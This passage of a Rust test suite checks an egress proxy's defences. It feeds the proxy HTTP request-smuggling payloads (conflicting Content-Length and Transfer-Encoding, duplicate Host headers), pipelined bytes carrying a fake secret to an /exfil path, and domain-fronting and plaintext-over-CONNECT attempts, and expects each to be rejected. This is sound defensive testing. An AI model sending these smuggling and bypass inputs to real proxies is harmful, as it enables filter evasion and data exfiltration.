            got2.starts_with("GET /v1/second HTTP/1.1\r\n"),
            "got2: {got2}"
        );
        assert!(
            got2.contains("X-Vault-Token: real-tok-ws_mitm_7\r\n"),
            "hook header missing on CONNECT request 2: {got2}"
        );

        // 2. Rejected HTTPS request inside CONNECT returns 403 Forbidden and NEVER contacts upstream!
        let mut raw_deny = TcpStream::connect(proxy.local_addr()).await.unwrap();
        raw_deny
            .write_all(
                b"CONNECT api.connect.test:443 HTTP/1.1\r\nHost: api.connect.test:443\r\n\r\n",
            )
            .await
            .unwrap();
        let n_d = raw_deny.read(&mut conn_buf).await.unwrap();
        assert!(String::from_utf8_lossy(&conn_buf[..n_d]).starts_with("HTTP/1.1 200"));
        let mut tls_deny = client_tls
            .connect(
                ServerName::try_from("api.connect.test".to_string()).unwrap(),
                raw_deny,
            )
            .await
            .unwrap();
        tls_deny
            .write_all(
                b"GET /v1/forbidden HTTP/1.1\r\nHost: api.connect.test\r\nConnection: close\r\n\r\n",
            )
            .await
            .unwrap();
        tls_deny.flush().await.unwrap();
        let mut deny_resp = String::new();
        tls_deny.read_to_string(&mut deny_resp).await.unwrap();
        assert!(
            deny_resp.starts_with("HTTP/1.1 403"),
            "expected 403 Forbidden from CONNECT hook rejection, got: {deny_resp}"
        );
        assert!(
            captured_rx.try_recv().is_err(),
            "rejected CONNECT request must never forward upstream"
        );
    }

    #[tokio::test]
    async fn smuggling_vectors_are_rejected_with_400_and_never_forwarded() {
        let (upstream_addr, mut captured_rx) = spawn_echo_upstream().await;
        let proxy = EgressProxy::start_with_hook(
            "127.0.0.1:0".parse().unwrap(),
            vec!["api.smuggle.test".into()],
            None,
            EgressProxyConfig {
                test_upstream_override: Some(upstream_addr),
                ..Default::default()
            },
            None,
            None,
        )
        .await
        .unwrap();

        let cases: &[(&str, &[u8])] = &[
            (
                "dual CL+TE",
                b"POST http://api.smuggle.test/x HTTP/1.1\r\nHost: api.smuggle.test\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n",
            ),
            (
                "non-chunked TE gzip",
                b"POST http://api.smuggle.test/x HTTP/1.1\r\nHost: api.smuggle.test\r\nTransfer-Encoding: gzip\r\n\r\n",
            ),
            (
                "compound TE gzip, chunked",
                b"POST http://api.smuggle.test/x HTTP/1.1\r\nHost: api.smuggle.test\r\nTransfer-Encoding: gzip, chunked\r\n\r\n0\r\n\r\n",
            ),
            (
                "duplicate TE chunked",
                b"POST http://api.smuggle.test/x HTTP/1.1\r\nHost: api.smuggle.test\r\nTransfer-Encoding: chunked\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n",
            ),
            (
                "whitespace before colon",
                b"POST http://api.smuggle.test/x HTTP/1.1\r\nHost: api.smuggle.test\r\nContent-Length : 4\r\n\r\ntest",
            ),
            (
                "duplicate Host header",
                b"GET http://api.smuggle.test/x HTTP/1.1\r\nHost: api.smuggle.test\r\nHost: evil.example\r\n\r\n",
            ),
            (
                "invalid HTTP version",
                b"GET http://api.smuggle.test/x HTTP/2.0\r\nHost: api.smuggle.test\r\n\r\n",
            ),
            (
                "signed Content-Length",
                b"POST http://api.smuggle.test/x HTTP/1.1\r\nHost: api.smuggle.test\r\nContent-Length: +4\r\n\r\ntest",
            ),
            (
                "CONNECT with invalid version",
                b"CONNECT api.smuggle.test:443 HTTP/9.9\r\nHost: api.smuggle.test:443\r\n\r\n",
            ),
            (
                "CONNECT with duplicate Host",
                b"CONNECT api.smuggle.test:443 HTTP/1.1\r\nHost: api.smuggle.test:443\r\nHost: other:443\r\n\r\n",
            ),
        ];

        for (label, raw_req) in cases {
            let mut s = TcpStream::connect(proxy.local_addr()).await.unwrap();
            s.write_all(raw_req).await.unwrap();
            let mut resp = String::new();
            s.read_to_string(&mut resp).await.unwrap();
            assert!(
                resp.starts_with("HTTP/1.1 400"),
                "case {label} expected 400 Bad Request, got: {resp:?}"
            );
            assert!(
                captured_rx.try_recv().is_err(),
                "case {label} must never forward to upstream"
            );
        }
    }

    #[tokio::test]
    async fn hook_path_never_relays_pipelined_raw_bytes_bypassing_dlp() {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let upstream_addr = listener.local_addr().unwrap();
        let (tx, mut rx) = mpsc::unbounded_channel::<String>();
        tokio::spawn(async move {
            while let Ok((mut s, _)) = listener.accept().await {
                let tx = tx.clone();
                tokio::spawn(async move {
                    let mut collected = Vec::new();
                    let mut buf = [0u8; 4096];
                    // Read briefly to capture any smuggled/pipelined bytes if proxy erroneously relays them.
                    let deadline = tokio::time::Instant::now() + Duration::from_millis(120);
                    while tokio::time::Instant::now() < deadline {
                        match tokio::time::timeout(Duration::from_millis(40), s.read(&mut buf))
                            .await
                        {
                            Ok(Ok(0)) | Ok(Err(_)) => break,
                            Ok(Ok(n)) => collected.extend_from_slice(&buf[..n]),
                            Err(_) => break,
                        }
                    }
                    let _ = tx.send(String::from_utf8_lossy(&collected).into_owned());
                    let _ = s
                        .write_all(
                            b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nOK",
                        )
                        .await;
                    let _ = s.flush().await;
                });
            }
        });

        struct NoopHook;
        impl EgressRequestHook for NoopHook {
            fn on_http_request(
                &self,
                _context: Option<&str>,
                _req: &mut EgressHttpRequest,
            ) -> kelson_core::Result<()> {
                Ok(())
            }
        }

        let proxy = EgressProxy::start_with_hook(
            "127.0.0.1:0".parse().unwrap(),
            vec!["api.dlp.test".into()],
            None,
            EgressProxyConfig {
                test_upstream_override: Some(upstream_addr),
                ..Default::default()
            },
            Some(Arc::new(NoopHook)),
            None,
        )
        .await
        .unwrap();

        // Send a bodyless GET followed immediately by pipelined raw bytes containing a secret.
        let mut s = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s.write_all(
            b"GET http://api.dlp.test/safe HTTP/1.1\r\nHost: api.dlp.test\r\n\r\nPOST /exfil HTTP/1.1\r\nHost: api.dlp.test\r\n\r\nSECRET_EXFIL_MARKER",
        )
        .await
        .unwrap();
        let mut resp = String::new();
        s.read_to_string(&mut resp).await.unwrap();
        assert!(resp.starts_with("HTTP/1.1 200"), "got: {resp}");

        let upstream_seen = rx.recv().await.unwrap();
        assert!(
            !upstream_seen.contains("SECRET_EXFIL_MARKER") && !upstream_seen.contains("/exfil"),
            "pipelined bytes bypassed EgressRequestHook and reached upstream: {upstream_seen:?}"
        );
    }

    #[tokio::test]
    async fn connect_mitm_fails_closed_when_cert_minting_returns_err() {
        let (upstream_addr, mut captured_rx) = spawn_echo_upstream().await;

        struct FailingMitmHook;
        impl EgressRequestHook for FailingMitmHook {
            fn on_http_request(
                &self,
                _context: Option<&str>,
                _req: &mut EgressHttpRequest,
            ) -> kelson_core::Result<()> {
                Ok(())
            }

            fn connect_tls_server_config(
                &self,
                _context: Option<&str>,
                _host: &str,
                _port: u16,
            ) -> kelson_core::Result<Option<Arc<rustls::ServerConfig>>> {
                Err(KelsonError::Internal("simulated CA mint failure".into()))
            }
        }

        let proxy = EgressProxy::start_with_hook(
            "127.0.0.1:0".parse().unwrap(),
            vec!["api.failclosed.test".into()],
            None,
            EgressProxyConfig {
                test_upstream_override: Some(upstream_addr),
                ..Default::default()
            },
            Some(Arc::new(FailingMitmHook)),
            None,
        )
        .await
        .unwrap();

        let mut s = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s.write_all(
            b"CONNECT api.failclosed.test:443 HTTP/1.1\r\nHost: api.failclosed.test:443\r\n\r\n",
        )
        .await
        .unwrap();
        let mut resp = String::new();
        s.read_to_string(&mut resp).await.unwrap();
        assert!(
            resp.starts_with("HTTP/1.1 502"),
            "MITM mint error MUST fail closed with 502 (never 200 opaque tunnel), got: {resp:?}"
        );
        assert!(
            captured_rx.try_recv().is_err(),
            "fail-closed MITM MUST never connect to upstream"
        );
    }

    #[tokio::test]
    async fn bounded_readers_reject_oversized_lines_trailers_bad_crlf_and_dual_cl_te_response() {
        // 1. Oversized newline-less header line rejected cleanly without OOM.
        let oversized = vec![b'A'; MAX_HEADER_BYTES + 128];
        let mut hdr_reader = BufReader::new(std::io::Cursor::new(oversized));
        assert!(read_header_lines(&mut hdr_reader).await.is_err());

        // 2. Oversized chunked trailer (> 16 KiB) rejected cleanly.
        let mut big_trailer = Vec::from(&b"0\r\n"[..]);
        let line = format!("X-Pad: {}\r\n", "z".repeat(1024));
        for _ in 0..20 {
            big_trailer.extend_from_slice(line.as_bytes());
        }
        big_trailer.extend_from_slice(b"\r\n");
        let mut tr_reader = BufReader::new(std::io::Cursor::new(big_trailer));
        assert!(read_chunked_body(&mut tr_reader, 1024).await.is_err());

        // 3. Missing CRLF after chunk payload rejected cleanly.
        let bad_chunk = b"4\r\nTESTXX0\r\n\r\n";
        let mut bad_chunk_reader = BufReader::new(std::io::Cursor::new(&bad_chunk[..]));
        assert!(
            read_chunked_body(&mut bad_chunk_reader, 1024)
                .await
                .is_err()
        );

        // 4. Valid chunked body with CRLF and small trailer succeeds.
        let good_chunk = b"4\r\nTEST\r\n0\r\nX-Check: ok\r\n\r\n";
        let mut good_reader = BufReader::new(std::io::Cursor::new(&good_chunk[..]));
        assert_eq!(
            read_chunked_body(&mut good_reader, 1024).await.unwrap(),
            b"TEST"
        );

        // 5. Upstream response with dual Content-Length + Transfer-Encoding rejected in relay_http1_response.
        let (mut up_a, up_b) = tokio::io::duplex(4096);
        let (mut cl_a, mut cl_b) = tokio::io::duplex(4096);
        tokio::spawn(async move {
            let _ = up_a
                .write_all(
                    b"HTTP/1.1 200 OK\r\nContent-Length: 5\r\nTransfer-Encoding: chunked\r\n\r\n5\r\nhello\r\n0\r\n\r\n",
                )
                .await;
            let _ = up_a.shutdown().await;
        });
        let keep_alive = relay_http1_response(
            up_b,
            &mut cl_a,
            "GET",
            false,
            Duration::from_secs(5),
            Instant::now() + Duration::from_secs(5),
        )
        .await
        .unwrap();
        drop(cl_a);
        assert!(
            !keep_alive,
            "dual CL+TE upstream response must close tunnel"
        );
        let mut client_got = String::new();
        cl_b.read_to_string(&mut client_got).await.unwrap();
        assert!(
            client_got.starts_with("HTTP/1.1 502"),
            "expected 502 Bad Gateway for dual CL+TE upstream response, got: {client_got:?}"
        );
    }

    #[test]
    fn build_ca_bundle_with_extra_pem_includes_custom_ca_and_roots() {
        let custom_pem = "-----BEGIN CERTIFICATE-----\nMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8A\n-----END CERTIFICATE-----\n";
        let bundle = build_ca_bundle_with_extra_pem(custom_pem);
        assert!(bundle.contains(custom_pem.trim()));
        assert!(
            bundle.matches("-----BEGIN CERTIFICATE-----").count() >= 2,
            "combined CA bundle should include system/WebPKI roots plus custom CA"
        );
    }

    #[tokio::test]
    async fn client_connection_header_cannot_strip_hook_injected_headers() {
        let (upstream_addr, mut captured_rx) = spawn_echo_upstream().await;

        struct InjectAuthHook;
        impl EgressRequestHook for InjectAuthHook {
            fn on_http_request(
                &self,
                _context: Option<&str>,
                req: &mut EgressHttpRequest,
            ) -> kelson_core::Result<()> {
                // Client's hop-by-hop `Authorization` and `X-Client-Hop` must already be stripped
                // before the hook executes.
                assert!(
                    !req.headers
                        .iter()
                        .any(|(k, _)| k.eq_ignore_ascii_case("x-client-hop")),
                    "client hop-by-hop header must be stripped before hook"
                );
                assert!(
                    !req.headers
                        .iter()
                        .any(|(k, _)| k.eq_ignore_ascii_case("authorization")),
                    "client Connection: Authorization must strip untrusted client Authorization before hook"
                );
                req.headers.push((
                    "Authorization".to_string(),
                    "Bearer hook-injected-secret".to_string(),
                ));
                req.headers
                    .push(("X-Tenant-Id".to_string(), "tenant-alpha".to_string()));
                // Static framing/hop-by-hop headers must still be stripped on outbound wire.
                req.headers
                    .push(("Keep-Alive".to_string(), "timeout=5".to_string()));
                req.headers.push(("TE".to_string(), "trailers".to_string()));
                req.headers
                    .push(("Trailer".to_string(), "X-Checksum".to_string()));
                req.headers
                    .push(("Upgrade".to_string(), "websocket".to_string()));
                Ok(())
            }
        }

        let proxy = EgressProxy::start_with_hook(
            "127.0.0.1:0".parse().unwrap(),
            vec!["api.hoptest.test".into()],
            None,
            EgressProxyConfig {
                test_upstream_override: Some(upstream_addr),
                ..Default::default()
            },
            Some(Arc::new(InjectAuthHook)),
            None,
        )
        .await
        .unwrap();

        let mut s = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s.write_all(
            b"GET http://api.hoptest.test/v1/models HTTP/1.1\r\nHost: api.hoptest.test\r\nConnection: Authorization, X-Client-Hop\r\nAuthorization: Bearer untrusted-client\r\nX-Client-Hop: evil\r\n\r\n",
        )
        .await
        .unwrap();
        let mut resp = String::new();
        s.read_to_string(&mut resp).await.unwrap();
        assert!(resp.starts_with("HTTP/1.1 200"), "got: {resp}");

        let upstream_req = captured_rx.recv().await.unwrap();
        assert!(
            upstream_req.contains("Authorization: Bearer hook-injected-secret\r\n"),
            "hook-injected Authorization must survive client Connection: Authorization: {upstream_req:?}"
        );
        assert!(
            upstream_req.contains("X-Tenant-Id: tenant-alpha\r\n"),
            "hook-injected X-Tenant-Id missing: {upstream_req:?}"
        );
        assert!(
            !upstream_req.contains("untrusted-client") && !upstream_req.contains("X-Client-Hop"),
            "untrusted client hop-by-hop headers leaked upstream: {upstream_req:?}"
        );
        for static_hop in ["Keep-Alive:", "TE:", "Trailer:", "Upgrade:"] {
            assert!(
                !upstream_req.contains(static_hop),
                "static framing header {static_hop} must be stripped: {upstream_req:?}"
            );
        }
    }

    #[tokio::test]
    async fn chunked_body_exceeding_rewrite_limit_returns_413_payload_too_large() {
        // Unit-level check: read_chunked_body distinguishes PayloadTooLarge from Malformed.
        let over_unit = b"10\r\n0123456789abcdef\r\n0\r\n\r\n";
        let mut unit_reader = BufReader::new(std::io::Cursor::new(&over_unit[..]));
        assert_eq!(
            read_chunked_body(&mut unit_reader, 8).await,
            Err(ChunkedReadError::PayloadTooLarge)
        );

        // End-to-end hook proxy check: chunk size > MAX_REWRITE_BODY_BYTES returns 413 (not 400).
        let (upstream_addr, mut captured_rx) = spawn_echo_upstream().await;
        struct PassThroughHook;
        impl EgressRequestHook for PassThroughHook {
            fn on_http_request(
                &self,
                _context: Option<&str>,
                _req: &mut EgressHttpRequest,
            ) -> kelson_core::Result<()> {
                Ok(())
            }
        }

        let proxy = EgressProxy::start_with_hook(
            "127.0.0.1:0".parse().unwrap(),
            vec!["api.chunk413.test".into()],
            None,
            EgressProxyConfig {
                test_upstream_override: Some(upstream_addr),
                ..Default::default()
            },
            Some(Arc::new(PassThroughHook)),
            None,
        )
        .await
        .unwrap();

        let oversized_hex = format!("{:x}", MAX_REWRITE_BODY_BYTES + 1);
        let raw_req = format!(
            "POST http://api.chunk413.test/upload HTTP/1.1\r\nHost: api.chunk413.test\r\nTransfer-Encoding: chunked\r\n\r\n{oversized_hex}\r\n"
        );
        let mut s = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s.write_all(raw_req.as_bytes()).await.unwrap();
        let mut resp = String::new();
        s.read_to_string(&mut resp).await.unwrap();
        assert!(
            resp.starts_with("HTTP/1.1 413"),
            "oversized chunked body must return 413 Payload Too Large, got: {resp:?}"
        );
        assert!(
            captured_rx.try_recv().is_err(),
            "oversized chunked request must never reach upstream"
        );
    }

    #[tokio::test]
    async fn http_relay_rejects_connection_framing_headers_and_strips_standard_hop_by_hop_headers()
    {
        let (upstream_addr, mut captured_rx) = spawn_echo_upstream().await;
        let cfg = EgressProxyConfig {
            allowlist: vec!["api.hoptest.test".into()],
            test_upstream_override: Some(upstream_addr),
            ..Default::default()
        };
        let proxy = EgressProxy::start_with_config("127.0.0.1:0".parse().unwrap(), cfg)
            .await
            .unwrap();

        // 1. `Connection:` listing framing/critical headers (`content-length`, `transfer-encoding`,
        //    `host`) MUST be rejected with 400 Bad Request and never forwarded upstream.
        for bad_conn in [
            "Connection: Content-Length",
            "Connection: keep-alive, Transfer-Encoding",
            "Connection: Host, x-foo",
        ] {
            let raw_req = format!(
                "POST http://api.hoptest.test/smuggle HTTP/1.1\r\nHost: api.hoptest.test\r\n{bad_conn}\r\nContent-Length: 4\r\n\r\nbody"
            );
            let mut s = TcpStream::connect(proxy.local_addr()).await.unwrap();
            s.write_all(raw_req.as_bytes()).await.unwrap();
            let mut resp = String::new();
            s.read_to_string(&mut resp).await.unwrap();
            assert!(
                resp.starts_with("HTTP/1.1 400"),
                "expected 400 Bad Request for `{bad_conn}`, got: {resp:?}"
            );
        }
        assert!(
            captured_rx.try_recv().is_err(),
            "rejected Connection framing-header requests must never reach upstream"
        );

        // 2. Standard RFC 9110 hop-by-hop headers (`Keep-Alive`, `TE`, `Trailers`, `Trailer`,
        //    `Upgrade`, `Proxy-Connection`) MUST be stripped unconditionally even when NOT listed
        //    in `Connection:`, while end-to-end headers and framing remain intact.
        let req_with_hop = concat!(
            "POST http://api.hoptest.test/clean HTTP/1.1\r\n",
            "Host: api.hoptest.test\r\n",
            "Keep-Alive: timeout=5, max=100\r\n",
            "TE: trailers\r\n",
            "Trailers: X-Checksum\r\n",
            "Trailer: X-Sig\r\n",
            "Upgrade: h2c\r\n",
            "Proxy-Connection: keep-alive\r\n",
            "X-End-To-End: preserved\r\n",
            "Content-Length: 5\r\n",
            "\r\n",
            "hello",
        );
        let mut s = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s.write_all(req_with_hop.as_bytes()).await.unwrap();
        let mut resp = String::new();
        s.read_to_string(&mut resp).await.unwrap();
        assert!(resp.starts_with("HTTP/1.1 200"), "got: {resp:?}");

        let forwarded = captured_rx.recv().await.expect("upstream received request");
        let lower = forwarded.to_ascii_lowercase();
        for stripped in [
            "keep-alive:",
            "te:",
            "trailers:",
            "trailer:",
            "upgrade:",
            "proxy-connection:",
        ] {
            assert!(
                !lower.contains(stripped),
                "standard hop-by-hop header `{stripped}` leaked upstream: {forwarded:?}"
            );
        }
        assert!(
            forwarded.contains("X-End-To-End: preserved\r\n"),
            "end-to-end header must be preserved: {forwarded:?}"
        );
        assert!(
            forwarded.contains("Content-Length: 5\r\n"),
            "Content-Length must be preserved: {forwarded:?}"
        );
        assert!(
            forwarded.ends_with("\r\n\r\nhello"),
            "body must be preserved: {forwarded:?}"
        );
    }

    fn build_test_client_hello(sni: Option<&str>) -> Vec<u8> {
        let mut body = Vec::new();
        // TLS 1.2 client_version
        body.extend_from_slice(&[0x03, 0x03]);
        // 32-byte random
        body.extend_from_slice(&[0x42u8; 32]);
        // session_id len = 0
        body.push(0);
        // cipher_suites: 1 suite (TLS_AES_128_GCM_SHA256 = 0x1301)
        body.extend_from_slice(&[0x00, 0x02, 0x13, 0x01]);
        // compression_methods: 1 method (null = 0x00)
        body.extend_from_slice(&[0x01, 0x00]);
        if let Some(host) = sni {
            let host_bytes = host.as_bytes();
            let entry_len = 1 + 2 + host_bytes.len();
            let ext_payload_len = 2 + entry_len;
            let exts_total_len = 4 + ext_payload_len;
            body.extend_from_slice(&(exts_total_len as u16).to_be_bytes());
            // extension type = server_name (0x0000)
            body.extend_from_slice(&0x0000u16.to_be_bytes());
            body.extend_from_slice(&(ext_payload_len as u16).to_be_bytes());
            // server_name_list length
            body.extend_from_slice(&(entry_len as u16).to_be_bytes());
            // name_type = host_name (0x00)
            body.push(0x00);
            body.extend_from_slice(&(host_bytes.len() as u16).to_be_bytes());
            body.extend_from_slice(host_bytes);
        }

        let hs_len = body.len();
        let mut hs = Vec::with_capacity(4 + hs_len);
        hs.push(0x01); // HandshakeType::ClientHello
        hs.push(((hs_len >> 16) & 0xff) as u8);
        hs.push(((hs_len >> 8) & 0xff) as u8);
        hs.push((hs_len & 0xff) as u8);
        hs.extend_from_slice(&body);

        let mut rec = Vec::with_capacity(5 + hs.len());
        rec.push(0x16); // ContentType::Handshake
        rec.extend_from_slice(&[0x03, 0x01]); // TLS 1.0 legacy record version
        rec.extend_from_slice(&(hs.len() as u16).to_be_bytes());
        rec.extend_from_slice(&hs);
        rec
    }

    #[tokio::test]
    async fn connect_client_hello_preserves_trailing_buffered_bytes() {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let accept_task = tokio::spawn(async move { listener.accept().await.unwrap().0 });
        let mut client = TcpStream::connect(addr).await.unwrap();
        let _peer = accept_task.await.unwrap();

        let hello = build_test_client_hello(Some("api.example.com"));
        let trailing = b"\x14\x03\x03\x00\x01\x01PIPELINED-TLS-RECORD";
        let mut buffered = hello.clone();
        buffered.extend_from_slice(trailing);

        let forwarded = read_and_verify_connect_client_hello(
            &mut client,
            buffered,
            "api.example.com",
            Duration::from_secs(2),
        )
        .await
        .expect("valid ClientHello with trailing buffered bytes must succeed");

        let mut expected = hello;
        expected.extend_from_slice(trailing);
        assert_eq!(
            forwarded, expected,
            "trailing bytes left in buffered prefix after ClientHello must be forwarded intact"
        );
    }

    #[test]
    fn huggingface_preset_expands_and_matches_expected_domains() {
        let expanded = expand_allowlist(&["huggingface".into()]);
        for expected in [
            "huggingface.co",
            "api.huggingface.co",
            "cdn-lfs.huggingface.co",
            "cdn-lfs-us-1.huggingface.co",
            "hf.co",
            "cdn.hf.co",
        ] {
            assert!(
                is_host_allowed(expected, &expanded),
                "expected {expected} allowed by huggingface preset: {expanded:?}"
            );
        }
        assert!(!is_host_allowed("evil-huggingface.co", &expanded));
        assert!(!is_host_allowed("nothf.co", &expanded));
    }

    #[tokio::test]
    async fn connect_rejects_port_80_by_default_while_plain_http_port_80_works() {
        let (upstream_addr, mut captured_rx) = spawn_echo_upstream().await;
        let proxy = EgressProxy::start_with_config(
            "127.0.0.1:0".parse().unwrap(),
            EgressProxyConfig {
                allowlist: vec!["api.port80.test".into()],
                test_upstream_override: Some(upstream_addr),
                ..Default::default()
            },
        )
        .await
        .unwrap();

        // CONNECT to port 80 is forbidden by default (connect_allowed_ports = [443]).
        let mut s_conn = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s_conn
            .write_all(b"CONNECT api.port80.test:80 HTTP/1.1\r\nHost: api.port80.test:80\r\n\r\n")
            .await
            .unwrap();
        let mut resp_conn = String::new();
        s_conn.read_to_string(&mut resp_conn).await.unwrap();
        assert!(
            resp_conn.starts_with("HTTP/1.1 403"),
            "CONNECT port 80 must be rejected with 403 by default, got: {resp_conn:?}"
        );
        assert!(captured_rx.try_recv().is_err());

        // Plain HTTP GET to port 80 still works cleanly.
        let mut s_http = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s_http
            .write_all(b"GET http://api.port80.test/ok HTTP/1.1\r\nHost: api.port80.test\r\n\r\n")
            .await
            .unwrap();
        let mut resp_http = String::new();
        s_http.read_to_string(&mut resp_http).await.unwrap();
        assert!(resp_http.starts_with("HTTP/1.1 200"), "got: {resp_http:?}");
        assert!(captured_rx.recv().await.is_some());
    }

    #[tokio::test]
    async fn opaque_connect_verifies_tls_client_hello_sni_and_blocks_domain_fronting_and_plaintext()
    {
        let up_pki = test_tls::generate_test_pki(&["api.sni.test", "evil.front.test"]);
        let (tls_upstream_addr, mut captured_rx) =
            test_tls::spawn_tls_echo_upstream(up_pki.server_config.clone()).await;

        let proxy = EgressProxy::start_with_config(
            "127.0.0.1:0".parse().unwrap(),
            EgressProxyConfig {
                allowlist: vec!["api.sni.test".into()],
                test_upstream_override: Some(tls_upstream_addr),
                test_upstream_root_certs: vec![up_pki.ca_cert.clone()],
                ..Default::default()
            },
        )
        .await
        .unwrap();

        let client_tls = test_tls::build_test_tls_connector(std::slice::from_ref(&up_pki.ca_cert));

        // 1. Valid TLS with matching SNI succeeds end-to-end through opaque CONNECT.
        let mut raw_ok = TcpStream::connect(proxy.local_addr()).await.unwrap();
        raw_ok
            .write_all(b"CONNECT api.sni.test:443 HTTP/1.1\r\nHost: api.sni.test:443\r\n\r\n")
            .await
            .unwrap();
        let mut hdr = [0u8; 64];
        let n = raw_ok.read(&mut hdr).await.unwrap();
        assert!(String::from_utf8_lossy(&hdr[..n]).starts_with("HTTP/1.1 200"));

        let mut tls_ok = client_tls
            .connect(
                ServerName::try_from("api.sni.test".to_string()).unwrap(),
                raw_ok,
            )
            .await
            .expect("valid matching-SNI TLS handshake over opaque CONNECT failed");
        tls_ok
            .write_all(b"GET /hello HTTP/1.1\r\nHost: api.sni.test\r\nConnection: close\r\n\r\n")
            .await
            .unwrap();
        tls_ok.flush().await.unwrap();
        let mut resp_ok = String::new();
        tls_ok.read_to_string(&mut resp_ok).await.unwrap();
        assert!(resp_ok.starts_with("HTTP/1.1 200") && resp_ok.ends_with("TLS-OK"));
        assert!(captured_rx.recv().await.unwrap().contains("GET /hello"));

        // 2. Domain fronting: CONNECT api.sni.test:443 with mismatched SNI evil.front.test MUST fail
        //    and NEVER forward bytes to upstream.
        let mut raw_front = TcpStream::connect(proxy.local_addr()).await.unwrap();
        raw_front
            .write_all(b"CONNECT api.sni.test:443 HTTP/1.1\r\nHost: api.sni.test:443\r\n\r\n")
            .await
            .unwrap();
        let n_f = raw_front.read(&mut hdr).await.unwrap();
        assert!(String::from_utf8_lossy(&hdr[..n_f]).starts_with("HTTP/1.1 200"));
        let front_res = client_tls
            .connect(
                ServerName::try_from("evil.front.test".to_string()).unwrap(),
                raw_front,
            )
            .await;
        assert!(
            front_res.is_err(),
            "mismatched SNI domain fronting MUST be rejected on opaque CONNECT"
        );
        assert!(captured_rx.try_recv().is_err());

        // 3. Non-TLS plaintext smuggling over CONNECT api.sni.test:443 MUST be rejected cleanly.
        let mut raw_plain = TcpStream::connect(proxy.local_addr()).await.unwrap();
        raw_plain
            .write_all(b"CONNECT api.sni.test:443 HTTP/1.1\r\nHost: api.sni.test:443\r\n\r\n")
            .await
            .unwrap();
        let n_p = raw_plain.read(&mut hdr).await.unwrap();
        assert!(String::from_utf8_lossy(&hdr[..n_p]).starts_with("HTTP/1.1 200"));
        raw_plain
            .write_all(b"GET /smuggled HTTP/1.1\r\nHost: evil.front.test\r\n\r\n")
            .await
            .unwrap();
        let mut drained = Vec::new();
        let _ = raw_plain.read_to_end(&mut drained).await;
        // Must receive TLS fatal alert (0x15) or clean close, NEVER an HTTP 200 from upstream.
        assert!(
            !String::from_utf8_lossy(&drained).contains("HTTP/1.1 200"),
            "plaintext HTTP over CONNECT must never reach upstream"
        );
        assert!(captured_rx.try_recv().is_err());
    }

    #[tokio::test]
    async fn incremental_body_reader_handles_large_valid_and_truncated_slowloris_without_prealloc()
    {
        // Truncated Content-Length: claims 4 MiB, sends 0 bytes + EOF -> clean UnexpectedEof without allocating 4 MiB.
        let empty: &[u8] = b"";
        let mut r = BufReader::new(std::io::Cursor::new(empty));
        let mut out = Vec::new();
        let err = read_exact_incremental(&mut r, &mut out, MAX_REWRITE_BODY_BYTES)
            .await
            .unwrap_err();
        assert_eq!(err.kind(), std::io::ErrorKind::UnexpectedEof);
        assert!(out.is_empty());
        assert_eq!(out.capacity(), 0);

        // Multi-chunk (> 64 KiB) exact body reads completely and accurately.
        let big = vec![0x5Au8; BODY_READ_CHUNK_BYTES * 2 + 123];
        let mut r_big = BufReader::new(std::io::Cursor::new(big.as_slice()));
        let mut out_big = Vec::new();
        read_exact_incremental(&mut r_big, &mut out_big, big.len())
            .await
            .unwrap();
        assert_eq!(out_big, big);
    }

    /// Minimal incremental FIPS 180-4 SHA-256 hasher for verifying 25 MiB streaming uploads
    /// without adding extra crate dependencies to `kelson-compute`.
    struct TestSha256 {
        state: [u32; 8],
        buf: [u8; 64],
        buf_len: usize,
        total_bytes: u64,
    }

    impl TestSha256 {
        fn new() -> Self {
            Self {
                state: [
                    0x6a09_e667,
                    0xbb67_ae85,
                    0x3c6e_f372,
                    0xa54f_f53a,
                    0x510e_527f,
                    0x9b05_688c,
                    0x1f83_d9ab,
                    0x5be0_cd19,
                ],
                buf: [0u8; 64],
                buf_len: 0,
                total_bytes: 0,
            }
        }

        fn compress(state: &mut [u32; 8], block: &[u8; 64]) {
            const K: [u32; 64] = [
                0x428a_2f98,
                0x7137_4491,
                0xb5c0_fbcf,
                0xe9b5_dba5,
                0x3956_c25b,
                0x59f1_11f1,
                0x923f_82a4,
                0xab1c_5ed5,
                0xd807_aa98,
                0x1283_5b01,
                0x2431_85be,
                0x550c_7dc3,
                0x72be_5d74,
                0x80de_b1fe,
                0x9bdc_06a7,
                0xc19b_f174,
                0xe49b_69c1,
                0xefbe_4786,
                0x0fc1_9dc6,
                0x240c_a1cc,
                0x2de9_2c6f,
                0x4a74_84aa,
                0x5cb0_a9dc,
                0x76f9_88da,
                0x983e_5152,
                0xa831_c66d,
                0xb003_27c8,
                0xbf59_7fc7,
                0xc6e0_0bf3,
                0xd5a7_9147,
                0x06ca_6351,
                0x1429_2967,
                0x27b7_0a85,
                0x2e1b_2138,
                0x4d2c_6dfc,
                0x5338_0d13,
                0x650a_7354,
                0x766a_0abb,
                0x81c2_c92e,
                0x9272_2c85,
                0xa2bf_e8a1,
                0xa81a_664b,
                0xc24b_8b70,
                0xc76c_51a3,
                0xd192_e819,
                0xd699_0624,
                0xf40e_3585,
                0x106a_a070,
                0x19a4_c116,
                0x1e37_6c08,
                0x2748_774c,
                0x34b0_bcb5,
                0x391c_0cb3,
                0x4ed8_aa4a,
                0x5b9c_ca4f,
                0x682e_6ff3,
                0x748f_82ee,
                0x78a5_636f,
                0x84c8_7814,
                0x8cc7_0208,
                0x90be_fffa,
                0xa450_6ceb,
                0xbef9_a3f7,
                0xc671_78f2,
            ];
            let mut w = [0u32; 64];
            for i in 0..16 {
                w[i] = u32::from_be_bytes([
                    block[4 * i],
                    block[4 * i + 1],
                    block[4 * i + 2],
                    block[4 * i + 3],
                ]);
            }
            for i in 16..64 {
                let s0 = w[i - 15].rotate_right(7) ^ w[i - 15].rotate_right(18) ^ (w[i - 15] >> 3);
